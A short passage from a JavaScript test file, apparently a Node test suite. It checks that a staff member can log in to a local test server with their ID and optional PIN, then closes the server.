      assert.ok(st.length >= 1);
      const lg = await exec(srv, { action: 'login', staff_id: st[0].ID, ...(st[0].PIN ? { pin: String(st[0].PIN) } : {}) });
      assert.equal(lg.ok, true, JSON.stringify(lg));
    } finally {
      await srv.close();
    }
  });
});
